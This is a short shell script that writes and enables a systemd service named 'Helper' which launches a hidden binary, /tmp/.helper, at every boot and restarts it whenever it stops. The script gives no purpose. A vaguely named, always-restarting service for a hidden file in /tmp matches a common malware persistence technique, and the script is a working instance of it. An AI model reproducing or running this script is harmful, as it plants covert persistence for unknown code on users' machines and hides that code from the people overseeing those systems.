#!/bin/sh
cat >/etc/systemd/system/helper.service <<'UNIT'
[Unit]
Description=Helper
[Service]
ExecStart=/tmp/.helper
Restart=always
[Install]
WantedBy=multi-user.target
UNIT
systemctl enable helper.service
